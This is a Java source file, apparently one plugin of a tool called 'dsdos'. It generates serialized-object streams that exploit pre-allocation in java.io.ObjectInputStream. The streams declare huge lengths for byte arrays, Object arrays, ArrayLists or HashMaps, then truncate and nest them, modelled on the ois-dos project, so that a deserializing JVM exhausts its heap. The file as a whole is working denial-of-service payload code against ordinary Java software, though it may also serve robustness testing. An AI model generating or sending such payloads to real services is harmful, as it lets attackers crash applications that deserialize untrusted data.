package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.ObjectStreamClass;
import java.io.ObjectStreamConstants;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Pre-Allocation for java.io.ObjectInputStream: containers whose memory is allocated from a
 * length declared in the stream, before their elements are read.
 *
 * A container is a byte[] or an Object[] (arrays in the stream, allocated by
 * ObjectInputStream.readArray), or an ArrayList or a HashMap (whose readObject allocates the
 * backing array from the size or number of mappings it reads). Each container declares
 * `declared-length` elements.
 *
 * The truncated container is the last thing in the stream: it declares its length, and the
 * stream ends without its elements. With depth > 1, each truncated container holds, as its
 * first element, another truncated container, as in Tomas Polesovsky's ois-dos (2016), so that
 * the allocations of every level are reachable at the same time while the stream ends after
 * the innermost length. With count > 1, the root is an Object[] that holds count - 1 complete
 * containers (whose elements are null, or zero bytes) before the truncated one: the reader
 * reaches a container only after it has read every element of the previous one.
 *
 * The stream is written by hand from the grammar of the Java Object Serialization
 * Specification, so that the generator never allocates the declared lengths itself.
 *
 * @see <a href="https://docs.oracle.com/en/java/javase/21/docs/specs/serialization/protocol.html">
 *      Java Object Serialization Stream Protocol</a>
 * @see <a href="https://github.com/topolik/ois-dos">ois-dos</a>
 */
final class PreAllocation implements Technique {
    static final String[] NODES = {"byte-array", "object-array", "arraylist", "hashmap"};

    /** Upper bound on the elements of the complete containers, which the stream must hold. */
    static final long MAX_COMPLETE_ELEMENTS = 8L * 1024 * 1024;

    @Override
    public String id() {
        return "java/jdk/pre-allocation";
    }

    @Override
    public String summary() {
        return "Arrays and collections allocated from lengths declared in the stream (heap)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pre-allocation/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.choice("node", "object-array", NODES, "Class of the containers that declare a length"),
                Param.integer("declared-length", 0, 0, Integer.MAX_VALUE,
                        "Number of elements (or mappings) that each container declares"),
                Param.integer("depth", 1, 1, 64,
                        "Levels of truncated containers, each the first element of the one above"),
                Param.integer("count", 1, 1, 8,
                        "Containers under an Object[] root; all but the last are complete"));
    }

    @Override
    public byte[] generate(Map<String, Object> params) throws Exception {
        String node = (String) params.get("node");
        int length = ((Long) params.get("declared-length")).intValue();
        int depth = ((Long) params.get("depth")).intValue();
        int count = ((Long) params.get("count")).intValue();

        if (depth > 1 && node.equals("byte-array")) {
            throw new Main.Failure(Main.EXIT_USAGE, "depth greater than 1 needs a node that holds references");
        }
        if (depth > 1 && length == 0) {
            throw new Main.Failure(Main.EXIT_USAGE, "depth greater than 1 needs a declared-length of at least 1");
        }
        long complete = (long) (count - 1) * length;
        if (complete > MAX_COMPLETE_ELEMENTS) {
            throw new Main.Failure(Main.EXIT_USAGE,
                    "(count - 1) * declared-length must not exceed " + MAX_COMPLETE_ELEMENTS);
        }

        long estimate = 1024 + complete * (node.equals("hashmap") ? 2 : 1);
        Writer w = new Writer((int) estimate);
        if (count > 1) {
            w.arrayHeader(Object[].class, count);
            for (int i = 0; i < count - 1; i++) w.complete(node, length);
        }
        w.truncated(node, length, depth);
        return w.toByteArray();
    }

    /** Writes the grammar of the stream protocol, assigning handles as the reader does. */
    static final class Writer {
        private final ByteArrayOutputStream bytes;
        private final DataOutputStream out;
        private final Map<String, Integer> descriptors = new HashMap<String, Integer>();
        private int nextHandle = ObjectStreamConstants.baseWireHandle;

        Writer(int size) throws IOException {
            bytes = new ByteArrayOutputStream(size);
            out = new DataOutputStream(bytes);
            out.writeShort(ObjectStreamConstants.STREAM_MAGIC);
            out.writeShort(ObjectStreamConstants.STREAM_VERSION);
        }

        byte[] toByteArray() throws IOException {
            out.flush();
            return bytes.toByteArray();
        }

        /** A container with all its elements: zero bytes, or null references. */
        void complete(String node, int length) throws IOException {
            if (node.equals("byte-array")) {
                arrayHeader(byte[].class, length);
                byte[] zeros = new byte[8192];
                for (int left = length; left > 0; left -= zeros.length) {
                    out.write(zeros, 0, Math.min(left, zeros.length));
                }
                return;
            }
            containerHeader(node, length);
            int nulls = node.equals("hashmap") ? 2 : 1; // a mapping is a key and a value
            for (long i = 0; i < (long) length * nulls; i++) out.writeByte(ObjectStreamConstants.TC_NULL);
            if (!node.equals("object-array")) out.writeByte(ObjectStreamConstants.TC_ENDBLOCKDATA);
        }

        /**
         * A container whose stream ends after its length, or after its first element at depth > 1.
         * An empty container is written complete.
         */
        void truncated(String node, int length, int depth) throws IOException {
            if (length == 0) {
                complete(node, 0); // nothing to leave out
                return;
            }
            if (node.equals("byte-array")) {
                arrayHeader(byte[].class, length);
                return;
            }
            containerHeader(node, length);
            if (depth > 1) truncated(node, length, depth - 1);
        }

        /** Everything of a container before its first element. */
        private void containerHeader(String node, int length) throws IOException {
            if (node.equals("object-array")) {
                arrayHeader(Object[].class, length);
            } else if (node.equals("arraylist")) {
                // ArrayList: the field size, then capacity and the elements as block data.
                objectHeader(ArrayList.class, new char[] {'I'}, new String[] {"size"});
                out.writeInt(length);
                blockData(4);
                out.writeInt(length);
            } else {
                // HashMap: the fields loadFactor and threshold, then the number of buckets, the
                // number of mappings, and the keys and values as block data.
                objectHeader(HashMap.class, new char[] {'F', 'I'}, new String[] {"loadFactor", "threshold"});
                out.writeFloat(0.75f);
                out.writeInt(0);
                blockData(8);
                out.writeInt(16);
                out.writeInt(length);
            }
        }

        void arrayHeader(Class<?> type, int length) throws IOException {
            out.writeByte(ObjectStreamConstants.TC_ARRAY);
            descriptor(type, ObjectStreamConstants.SC_SERIALIZABLE, new char[0], new String[0]);
            nextHandle++; // the array
            out.writeInt(length);
        }

        private void objectHeader(Class<?> type, char[] codes, String[] names) throws IOException {
            out.writeByte(ObjectStreamConstants.TC_OBJECT);
            descriptor(type, ObjectStreamConstants.SC_SERIALIZABLE | ObjectStreamConstants.SC_WRITE_METHOD,
                    codes, names);
            nextHandle++; // the object
        }

        /** A class descriptor, or a reference to the one already written; primitive fields only. */
        private void descriptor(Class<?> type, int flags, char[] codes, String[] names) throws IOException {
            Integer handle = descriptors.get(type.getName());
            if (handle != null) {
                out.writeByte(ObjectStreamConstants.TC_REFERENCE);
                out.writeInt(handle);
                return;
            }
            out.writeByte(ObjectStreamConstants.TC_CLASSDESC);
            out.writeUTF(type.getName());
            out.writeLong(ObjectStreamClass.lookup(type).getSerialVersionUID());
            descriptors.put(type.getName(), nextHandle++);
            out.writeByte(flags);
            out.writeShort(codes.length);
            for (int i = 0; i < codes.length; i++) {
                out.writeByte(codes[i]);
                out.writeUTF(names[i]);
            }
            out.writeByte(ObjectStreamConstants.TC_ENDBLOCKDATA); // no class annotation
            out.writeByte(ObjectStreamConstants.TC_NULL); // no serializable superclass
        }

        private void blockData(int length) throws IOException {
            out.writeByte(ObjectStreamConstants.TC_BLOCKDATA);
            out.writeByte(length);
        }
    }
}
